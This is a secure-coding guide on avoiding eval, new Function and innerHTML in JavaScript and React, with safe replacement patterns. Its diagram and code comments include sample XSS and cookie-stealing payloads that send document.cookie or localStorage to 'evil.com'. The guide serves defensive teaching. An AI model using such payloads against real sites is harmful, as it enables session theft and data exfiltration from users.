# Avoiding eval / innerHTML — Code Injection Prevention

## What It Does

Replace all dynamic code execution patterns — `eval()`, `new Function()`, template string concatenation for HTML, and direct `innerHTML` assignment — with safe alternatives that treat data as text, not code. Every string that becomes executable code is a potential injection vector.

## Why It Matters

```mermaid
flowchart TD
    A["User-controlled string reaches<br/>eval() / new Function() / innerHTML"] --> B["Attack payload injected"]
    B --> C["<script>fetch('evil.com?c='+doc.cookie)</script>"]
    B --> D["javascript:alert(document.domain)"]
    B --> E["<img src=x onerror=fetch('evil.com?d='+localStorage)"]

    C --> F["Browser executes script<br/>in origin of your app"]
    D --> F
    E --> F

    F --> G["Credentials, session tokens,<br/>personal data exfiltrated"]

    style A fill:#ffcccc
    style G fill:#ffcccc
```

**Without safe alternatives:**
- Third-party SDK returns user name: `"John"; fetch('evil.com?c='+document.cookie)` → eval executes attacker script
- Rich text editor serializes: `<img onerror="...">` → innerHTML stores and executes
- Config parser: `new Function('return ' + configValue)` → arbitrary code execution

**With safe alternatives:**
- React renders text: `dangerouslySetInnerHTML` after DOMPurify → only safe tags remain
- JSON.parse for data: `JSON.parse(userInput)` → data, not code
- TextContent / safe DOM APIs: data cannot become code

## Dangerous APIs Audit Checklist

Every usage of these APIs requires a security review. If you find them, replace.

| Dangerous API | Risk | Safe Alternative |
|---|---|---|
| `eval("...")` | Executes arbitrary JS | `JSON.parse()` for data, message passing for code |
| `new Function("...")` | Same as eval | Refactor to named functions, event handlers |
| `setTimeout(string, ...)` | String evaluated as code | `setTimeout(fn, delay)` with function reference |
| `setInterval(string, ...)` | String evaluated as code | `setInterval(fn, delay)` with function reference |
| `new AsyncFunction("...")` | Async eval | Use async function + proper await |
| `element.innerHTML = untrusted` | XSS injection | `textContent`, `DOMPurify.sanitize()`, React's dangerouslySetInnerHTML |
| `element.outerHTML = untrusted` | Same as innerHTML | Replace entire element or use safe DOM APIs |
| `document.write()` | Injected script executes immediately | `document.createElement()` + `appendChild()` |
| `insertAdjacentHTML()` | Cannot sanitize per-element | Use `textContent` or DOMPurify + `appendChild()` |
| `srcdoc` attribute | Treated as same-origin HTML | Use `src` with sanitized URL, not raw HTML |
| `v-html` (Vue) | Same as innerHTML | Use DOMPurify + v-text or {{ expression }} |
| `[style].cssText` | CSS injection, data exfil | Use `element.style.setProperty()` with validation |

## Replace eval — Use Message Passing

```typescript
// ❌ NEVER — eval executes arbitrary code
function calculateDiscount(config: string, userId: string) {
  // config could be: "fetch('evil.com?u='+document.cookie)"  ← attacker controls config
  const fn = new Function("userId", `return ${config}`);
  return fn(userId);
}

// ✅ Safe — data stays as data, no code execution
function calculateDiscount(discountRules: DiscountRule[], userId: string): number {
  const rule = discountRules.find((r) => r.userId === userId);
  if (!rule) return 0;

  switch (rule.type) {
    case "percentage":
      return rule.value / 100;
    case "fixed":
      return rule.value;
    case "tiered":
      return applyTieredDiscount(rule.tiers, rule.threshold);
    default:
      return 0;
  }
}

type DiscountRule =
  | { type: "percentage"; value: number; userId: string }
  | { type: "fixed"; value: number; userId: string }
  | { type: "tiered"; tiers: Tier[]; threshold: number };
```

## Replace eval with Worker Message Passing (Secure Sandboxing)

```typescript
// lib/sandbox/calculatorWorker.ts
/**
 * Run untrusted calculations in a Web Worker — isolated from the main thread.
 * The worker has no access to DOM, localStorage, cookies, or fetch.
 * If calculation code tries to access these, it throws — not executes.
 */
const workerCode = `
  self.onmessage = function(e) {
    const { expression, context } = e.data;
    try {
      // Instead of eval, parse and evaluate safely
      // For math expressions, use a math parser library
      // This example shows the pattern — use a proper expression parser
      const result = safeEvaluate(expression, context);
      self.postMessage({ success: true, result });
    } catch (err) {
      self.postMessage({ success: false, error: err.message });
    }
  };

  function safeEvaluate(expr, ctx) {
    // Whitelist-based math evaluator — no eval
    // Parse expr as tokens, evaluate only safe math operations
    return ctx; // placeholder
  }
`;

const blob = new Blob([workerCode], { type: "application/javascript" });
const workerUrl = URL.createObjectURL(blob);

export function createCalculationWorker(): Worker {
  return new Worker(workerUrl);
}

export function evaluateInWorker(worker: Worker, expression: string, context: object): Promise<number> {
  return new Promise((resolve, reject) => {
    const timeout = setTimeout(() => {
      reject(new Error("Calculation timed out"));
    }, 5000); // Infinite loop protection

    worker.onmessage = (e) => {
      clearTimeout(timeout);
      if (e.data.success) {
        resolve(e.data.result);
      } else {
        reject(new Error(e.data.error));
      }
    };
    worker.onerror = reject;
    worker.postMessage({ expression, context });
  });
}
```

## Replace innerHTML — Use Safe DOM APIs

```typescript
// ❌ NEVER — innerHTML interprets string as HTML, executes any scripts inside
function renderComment(comment: { author: string; text: string }) {
  const el = document.getElementById("comments");
  el.innerHTML = `<strong>${comment.author}</strong>: ${comment.text}`;
  // If comment.text = "<img src=x onerror=alert(1)>", script executes
}

// ✅ Safe — textContent treats everything as text, no HTML interpretation
function renderCommentSafe(author: string, text: string) {
  const container = document.createElement("div");

  const authorEl = document.createElement("strong");
  authorEl.textContent = author; // textContent escapes < > & automatically

  const textEl = document.createElement("span");
  textEl.textContent = text;

  container.appendChild(authorEl);
  container.appendChild(document.createTextNode(": "));
  container.appendChild(textEl);

  document.getElementById("comments")!.appendChild(container);
}

// ✅ For rich HTML content — use DOMPurify first, then safely append
function renderRichComment(htmlContent: string) {
  const clean = DOMPurify.sanitize(htmlContent, {
    ALLOWED_TAGS: ["b", "i", "em", "strong", "p", "br", "ul", "ol", "li"],
    ALLOWED_ATTR: ["href", "target", "rel"],
  });

  const container = document.createElement("div");
  // Use innerHTML only on a detached element — never with untrusted content directly
  container.innerHTML = clean; // clean is already sanitized, safe to render
  document.getElementById("comments")!.appendChild(container);
}
```

## React — Replace dangerouslySetInnerHTML with Safe Alternatives

```typescript
// ❌ NEVER — raw HTML without sanitization
function ProductDescription({ html }: { html: string }) {
  return <div dangerouslySetInnerHTML={{ __html: html }} />;
}

// ✅ Safe — sanitize first, only then use dangerouslySetInnerHTML
function ProductDescription({ html }: { html: string }) {
  const safe = useSanitizedHTML(html);
  return <div dangerouslySetInnerHTML={{ __html: safe }} />;
}

// ✅ Safest — if content doesn't need HTML, use textContent
function ProductDescriptionText({ text }: { text: string }) {
  return <div>{text}</div>; // React escapes text automatically
}

// ✅ Safe pattern for user comments — escape names separately from content
function Comment({ author, body }: { author: string; body: string }) {
  return (
    <div>
      {/* Author is a single word/name — safely rendered as text */}
      <strong>{author}</strong>
      {/* Body sanitized via DOMPurify before dangerouslySetInnerHTML */}
      <div dangerouslySetInnerHTML={{ __html: useSanitizedHTML(body) }} />
    </div>
  );
}
```

## CSS Injection Prevention

```typescript
// ❌ NEVER — cssText allows JavaScript execution in some browsers
element.style.cssText = userProvidedStyle;
// userProvidedStyle = "url('javascript:alert(1)')"  ← executes in IE/old browsers

// ✅ Safe — set individual properties with validation
element.style.setProperty("color", userProvidedColor);
element.style.setProperty("font-size", userProvidedSize);

// ✅ Safe — use CSS custom properties (variables) instead of dynamic CSS
element.style.setProperty("--user-color", userProvidedColor);

// ❌ NEVER — dynamic CSS with user input in style attribute
// <div style={`color: ${userColor}`} />  ← if userColor = "red; url('j:alert(1)')"
// ✅ Safe — validation before assignment
function setSafeColor(property: string, value: string) {
  const safeColors = /^#[0-9A-Fa-f]{3,6}$/;
  if (safeColors.test(value)) {
    element.style.setProperty(property, value);
  }
}
```

## Key Insight

> **`eval()` is never safe — not even with a sanitized string.** The moment `eval` appears in your code, any future variable that flows into it (from a config file, API response, localStorage, or user input) is a potential RCE vector. If you can't eliminate `eval`, move it to a Web Worker with zero access to the DOM, cookies, or fetch — and treat the boundary between your main thread and the worker as untrusted.

## Anti-Patterns

| Anti-Pattern | Problem | Solution |
|---|---|---|
| `new Function(data)` for JSON parsing | Attacker controls data → arbitrary code execution | Use `JSON.parse(data)` which only parses data |
| `setTimeout(expr, 0)` with user string | String evaluated as JS after timeout | `setTimeout(() => handleUserInput(data), 0)` with named function |
| Rich text editor storing raw HTML | Stored XSS — every page view executes attacker script | Store clean HTML via DOMPurify server-side before DB write |
| Dynamic CSS from user input | `url('javascript:...')` in CSS executes in IE/older browsers | Use safelist validation, CSS custom properties |
| Template literals for HTML construction | ``<div>${userInput</div>`` — if userInput contains `<script>`, it executes | Use DOMPurify sanitization before inserting |
| `insertAdjacentHTML` with user data | No sanitization possible on per-element basis | Use `textContent` or DOMPurify + `appendChild()` |
| Dynamic module loading with user path | `import(dynamicPath)` — path traversal attack possible | Validate path against safelist of allowed modules |
| Deserializing untrusted JSON with code | `JSON.parse` cannot execute code — but some deserialize libs can | Only use `JSON.parse`, never `eval` or `new Function` on serialized data |